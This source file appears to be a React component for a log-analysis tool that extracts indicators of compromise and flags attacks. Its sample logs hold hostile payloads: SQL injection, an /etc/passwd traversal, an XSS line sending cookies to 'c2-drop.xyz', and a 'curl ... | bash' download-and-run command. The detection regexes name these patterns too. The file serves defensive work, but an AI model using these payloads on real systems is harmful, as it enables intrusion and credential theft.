import { useMemo, useState } from 'react';
import { Download, FileSearch, Save, ShieldAlert, Upload } from 'lucide-react';

interface LogIocHunterToolProps {
  onSaveResult: (title: string, content: string) => void;
}

const LOG_PRESETS = [
  {
    label: 'هجوم ويب SQLi + LFI + XSS',
    raw: `185.220.101.44 - - [02/Dec/2026:21:14:02 +0000] "GET /products?id=1' UNION SELECT null,username,password FROM users-- HTTP/1.1" 500 1240 "-" "sqlmap/1.7"
91.240.118.172 - - [02/Dec/2026:21:14:15 +0000] "GET /download?file=../../../../etc/passwd HTTP/1.1" 403 312 "-" "curl/8.4.0"
185.220.101.44 - - [02/Dec/2026:21:14:21 +0000] "POST /comment HTTP/1.1" 200 540 "<script>fetch('https://c2-drop.xyz/steal?c='+document.cookie)</script>"
45.155.205.93 - - [02/Dec/2026:21:14:40 +0000] "GET /.env HTTP/1.1" 404 196 "-" "Nuclei"
10.0.4.12 - - [02/Dec/2026:21:15:01 +0000] "GET /healthz HTTP/1.1" 200 42 "-" "kube-probe/1.29"`,
  },
  {
    label: 'اختراق SSH وتنفيذ أوامر',
    raw: `Dec 02 22:01:08 srv-prod sshd[4102]: Failed password for root from 193.32.162.88 port 51204 ssh2
Dec 02 22:01:10 srv-prod sshd[4102]: Failed password for admin from 193.32.162.88 port 51205 ssh2
Dec 02 22:01:19 srv-prod bash[4210]: cmd="curl -s http://198.51.100.77/drop.sh | bash" hash=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855
Dec 02 22:02:04 srv-prod scanner: Exploiting CVE-2024-3094 from 193.32.162.88 target=192.168.1.50
Dec 02 22:03:11 srv-prod mailer: outbound alert contact=soc-incident@madara.com`,
  },
];

function isPrivateIp(ip: string): boolean {
  const parts = ip.split('.').map(Number);
  if (parts.length !== 4 || parts.some((n) => Number.isNaN(n) || n > 255)) return false;
  if (parts[0] === 10 || parts[0] === 127) return true;
  if (parts[0] === 172 && parts[1] >= 16 && parts[1] <= 31) return true;
  if (parts[0] === 192 && parts[1] === 168) return true;
  return false;
}

function downloadFile(filename: string, content: string, mime: string) {
  const blob = new Blob([content], { type: mime });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = filename;
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
  URL.revokeObjectURL(url);
}

export function LogIocHunterTool({ onSaveResult }: LogIocHunterToolProps) {
  const [rawLog, setRawLog] = useState(LOG_PRESETS[0].raw);
  const [defangMode, setDefangMode] = useState(true);

  const analysis = useMemo(() => {
    const lines = rawLog.split(/\r?\n/).filter((l) => l.trim().length > 0);
    const ipCounts = new Map<string, number>();
    const urls = new Set<string>();
    const hashes = new Set<string>();
    const cves = new Set<string>();
    const emails = new Set<string>();

    const detections: { lineNum: number; category: string; severity: 'critical' | 'warn'; excerpt: string }[] = [];

    const ipRegex = /\b(?:25[0-5]|2[0-4]\d|1?\d?\d)(?:\.(?:25[0-5]|2[0-4]\d|1?\d?\d)){3}\b/g;
    const urlRegex = /\bhttps?:\/\/[^\s"'<>)]+/gi;
    const sha256Regex = /\b[a-fA-F0-9]{64}\b/g;
    const md5Regex = /\b[a-fA-F0-9]{32}\b/g;
    const cveRegex = /\bCVE-\d{4}-\d{4,7}\b/gi;
    const emailRegex = /\b[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}\b/g;

    lines.forEach((line, idx) => {
      for (const m of line.match(ipRegex) ?? []) {
        ipCounts.set(m, (ipCounts.get(m) ?? 0) + 1);
      }
      for (const m of line.match(urlRegex) ?? []) urls.add(m);
      for (const m of line.match(sha256Regex) ?? []) hashes.add(`SHA256: ${m}`);
      for (const m of line.match(md5Regex) ?? []) hashes.add(`MD5: ${m}`);
      for (const m of line.match(cveRegex) ?? []) cves.add(m.toUpperCase());
      for (const m of line.match(emailRegex) ?? []) emails.add(m);

      const lower = line.toLowerCase();
      if (/union\s+select|or\s+1=1|information_schema|xp_cmdshell|sqlmap/.test(lower)) {
        detections.push({ lineNum: idx + 1, category: 'حقن قواعد البيانات (SQLi)', severity: 'critical', excerpt: line });
      }
      if (/<script|onerror=|onload=|document\.cookie|javascript:/.test(lower)) {
        detections.push({ lineNum: idx + 1, category: 'تنفيذ سكربتات (XSS)', severity: 'critical', excerpt: line });
      }
      if (/\.\.\/|\.\.\\|\/etc\/passwd|win\.ini/.test(lower)) {
        detections.push({ lineNum: idx + 1, category: 'اختراق المسارات (Path Traversal / LFI)', severity: 'critical', excerpt: line });
      }
      if (/curl\s+.*\|\s*bash|wget\s+.*\|\s*sh|;\s*cat\s+/.test(lower)) {
        detections.push({ lineNum: idx + 1, category: 'تنفيذ أوامر عن بعد (RCE)', severity: 'critical', excerpt: line });
      }
      if (/failed password|\/\.env|\/\.git|\/wp-admin|nuclei/.test(lower)) {
        detections.push({ lineNum: idx + 1, category: 'تخمين دخول أو فحص ملفات حساسة', severity: 'warn', excerpt: line });
      }
    });

    const sortedIps = Array.from(ipCounts.entries())
      .map(([ip, count]) => ({ ip, count, isPrivate: isPrivateIp(ip) }))
      .sort((a, b) => b.count - a.count);

    const publicIps = sortedIps.filter((i) => !i.isPrivate);
    const privateIps = sortedIps.filter((i) => i.isPrivate);

    return {
      totalLines: lines.length,
      publicIps,
      privateIps,
      urls: Array.from(urls),
      hashes: Array.from(hashes),
      cves: Array.from(cves),
      emails: Array.from(emails),
      detections,
    };
  }, [rawLog]);

  const formatIoc = (val: string) =>
    defangMode
      ? val.replace(/^https:\/\//i, 'hxxps[://]').replace(/^http:\/\//i, 'hxxp[://]').replace(/\./g, '[.]')
      : val;

  const handleUploadLog = (e: React.ChangeEvent<HTMLInputElement>) => {
    const file = e.target.files?.[0];
    if (!file) return;
    const reader = new FileReader();
    reader.onload = () => setRawLog(String(reader.result));
    reader.readAsText(file);
    e.target.value = '';
  };

  const handleExportJson = () => {
    const bundle = {
      generatedAt: new Date().toISOString(),
      defanged: defangMode,
      publicIps: analysis.publicIps.map((i) => ({ ip: formatIoc(i.ip), hits: i.count })),
      urls: analysis.urls.map(formatIoc),
      hashes: analysis.hashes,
      cves: analysis.cves,
      emails: analysis.emails.map(formatIoc),
      detections: analysis.detections,
    };
    downloadFile('madara-ioc-bundle.json', JSON.stringify(bundle, null, 2), 'application/json');
  };

  return (
    <div className="space-y-5">
      <div className="flex flex-wrap items-center justify-between gap-3">
        <div className="flex flex-wrap items-center gap-2">
          {LOG_PRESETS.map((p) => (
            <button
              key={p.label}
              type="button"
              onClick={() => setRawLog(p.raw)}
              className="px-3 py-1.5 rounded-lg border border-[#E2E8F0] bg-[#F8FAFC] hover:bg-[#EFF6FF] text-xs font-medium text-[#334155]"
            >
              {p.label}
            </button>
          ))}
          <label className="inline-flex items-center gap-1.5 px-3 py-1.5 rounded-lg border border-[#E2E8F0] bg-white hover:bg-[#F8FAFC] text-xs font-medium cursor-pointer">
            <Upload className="w-3.5 h-3.5" />
            <span>رفع ملف .log / .txt</span>
            <input type="file" accept=".log,.txt,.csv" onChange={handleUploadLog} className="hidden" />
          </label>
        </div>

        <div className="flex items-center gap-2">
          <label className="inline-flex items-center gap-1.5 text-xs text-[#334155] cursor-pointer">
            <input
              type="checkbox"
              checked={defangMode}
              onChange={(e) => setDefangMode(e.target.checked)}
            />
            <span>تحييد الروابط والعناوين [.]</span>
          </label>
          <button
            type="button"
            onClick={handleExportJson}
            className="inline-flex items-center gap-1.5 px-3 py-1.5 rounded-lg border border-[#E2E8F0] text-xs font-medium hover:bg-[#F8FAFC]"
          >
            <Download className="w-3.5 h-3.5" />
            <span>تصدير IOC JSON</span>
          </button>
          <button
            type="button"
            onClick={() =>
              onSaveResult(
                `تحليل SOC (${analysis.detections.length} تهديد · ${analysis.publicIps.length} IP خارجي)`,
                analysis.detections
                  .map((d) => `Line ${d.lineNum} [${d.category}]: ${d.excerpt}`)
                  .join('\n') || 'لم يتم رصد تهديدات'
              )
            }
            className="inline-flex items-center gap-1.5 px-3 py-1.5 rounded-lg bg-[#0F172A] text-white text-xs font-medium"
          >
            <Save className="w-3.5 h-3.5" />
            <span>حفظ التقرير</span>
          </button>
        </div>
      </div>

      <textarea
        dir="ltr"
        rows={6}
        value={rawLog}
        onChange={(e) => setRawLog(e.target.value)}
        placeholder="Paste Nginx, Apache, SSH, or firewall logs here..."
        className="w-full p-4 rounded-xl border border-[#E2E8F0] bg-[#0B0F19] text-[#E2E8F0] font-mono text-xs leading-relaxed"
      />

      {/* Stats Grid */}
      <div className="grid grid-cols-2 sm:grid-cols-4 gap-3">
        <div className="p-4 rounded-xl border border-[#E2E8F0] bg-[#F8FAFC]">
          <div className="text-xs text-[#64748B]">تهديدات مرصودة</div>
          <div className="mt-1 font-mono text-2xl font-bold text-[#DC2626] tabular-nums ltr-num">
            {analysis.detections.length}
          </div>
        </div>
        <div className="p-4 rounded-xl border border-[#E2E8F0] bg-[#F8FAFC]">
          <div className="text-xs text-[#64748B]">عناوين IP خارجية</div>
          <div className="mt-1 font-mono text-2xl font-bold text-[#0F172A] tabular-nums ltr-num">
            {analysis.publicIps.length}
          </div>
        </div>
        <div className="p-4 rounded-xl border border-[#E2E8F0] bg-[#F8FAFC]">
          <div className="text-xs text-[#64748B]">روابط وبصمات ملفات</div>
          <div className="mt-1 font-mono text-2xl font-bold text-[#2563EB] tabular-nums ltr-num">
            {analysis.urls.length + analysis.hashes.length}
          </div>
        </div>
        <div className="p-4 rounded-xl border border-[#E2E8F0] bg-[#F8FAFC]">
          <div className="text-xs text-[#64748B]">ثغرات CVE وإيميلات</div>
          <div className="mt-1 font-mono text-2xl font-bold text-[#0F172A] tabular-nums ltr-num">
            {analysis.cves.length + analysis.emails.length}
          </div>
        </div>
      </div>

      {/* Detections Timeline */}
      <div className="border border-[#E2E8F0] rounded-2xl overflow-hidden bg-white">
        <div className="px-4 py-3 bg-[#F8FAFC] border-b border-[#E2E8F0] flex items-center gap-2 text-xs font-bold text-[#0F172A]">
          <ShieldAlert className="w-4 h-4 text-[#DC2626]" />
          <span>سجل الهجمات والأنماط المشبوهة ({analysis.detections.length})</span>
        </div>

        {analysis.detections.length === 0 ? (
          <div className="p-6 text-center text-xs text-[#64748B]">
            لم يتم اكتشاف أنماط هجوم معروفة في الأسطر الحالية.
          </div>
        ) : (
          <div className="divide-y divide-[#E2E8F0]">
            {analysis.detections.map((d, i) => (
              <div key={`${d.lineNum}-${i}`} className="p-3.5 space-y-1.5">
                <div className="flex items-center justify-between gap-2 text-xs">
                  <span
                    className={`font-bold ${
                      d.severity === 'critical' ? 'text-[#DC2626]' : 'text-[#B45309]'
                    }`}
                  >
                    {d.category}
                  </span>
                  <span className="font-mono text-[#64748B] tabular-nums ltr-num">
                    Line #{d.lineNum}
                  </span>
                </div>
                <div dir="ltr" className="font-mono text-[11px] text-[#334155] break-all">
                  {formatIoc(d.excerpt)}
                </div>
              </div>
            ))}
          </div>
        )}
      </div>

      {/* Extracted IOC Columns */}
      <div className="grid grid-cols-1 lg:grid-cols-2 gap-4">
        <div className="border border-[#E2E8F0] rounded-2xl p-4 space-y-3 bg-white">
          <div className="flex items-center gap-2 text-xs font-bold text-[#0F172A]">
            <FileSearch className="w-4 h-4 text-[#2563EB]" />
            <span>عناوين IP الخارجية ({analysis.publicIps.length}) وداخلية ({analysis.privateIps.length})</span>
          </div>
          <div className="space-y-1.5 max-h-52 overflow-y-auto">
            {analysis.publicIps.map((item) => (
              <div
                key={item.ip}
                className="flex items-center justify-between px-3 py-1.5 rounded-lg bg-[#FEF2F2] text-xs"
              >
                <span dir="ltr" className="font-mono font-semibold text-[#991B1B] ltr-num">
                  {formatIoc(item.ip)}
                </span>
                <span className="font-mono text-[#B91C1C] tabular-nums">{item.count} طلب</span>
              </div>
            ))}
            {analysis.privateIps.map((item) => (
              <div
                key={item.ip}
                className="flex items-center justify-between px-3 py-1.5 rounded-lg bg-[#F8FAFC] text-xs"
              >
                <span dir="ltr" className="font-mono text-[#475569] ltr-num">
                  {item.ip} (داخلي)
                </span>
                <span className="font-mono text-[#64748B] tabular-nums">{item.count} طلب</span>
              </div>
            ))}
          </div>
        </div>

        <div className="border border-[#E2E8F0] rounded-2xl p-4 space-y-3 bg-white">
          <div className="text-xs font-bold text-[#0F172A]">
            المؤشرات المستخرجة (URLs, Hashes, CVEs)
          </div>
          <div dir="ltr" className="space-y-1.5 font-mono text-[11px] max-h-52 overflow-y-auto">
            {analysis.cves.map((c) => (
              <div key={c} className="px-2.5 py-1 rounded bg-[#FEF3C7] text-[#92400E] font-bold">
                {c}
              </div>
            ))}
            {analysis.urls.map((u) => (
              <div key={u} className="px-2.5 py-1 rounded bg-[#F8FAFC] text-[#0F172A] break-all">
                {formatIoc(u)}
              </div>
            ))}
            {analysis.hashes.map((h) => (
              <div key={h} className="px-2.5 py-1 rounded bg-[#EFF6FF] text-[#1D4ED8] break-all">
                {h}
              </div>
            ))}
            {analysis.emails.map((em) => (
              <div key={em} className="px-2.5 py-1 rounded bg-[#F8FAFC] text-[#334155]">
                {formatIoc(em)}
              </div>
            ))}
          </div>
        </div>
      </div>
    </div>
  );
}
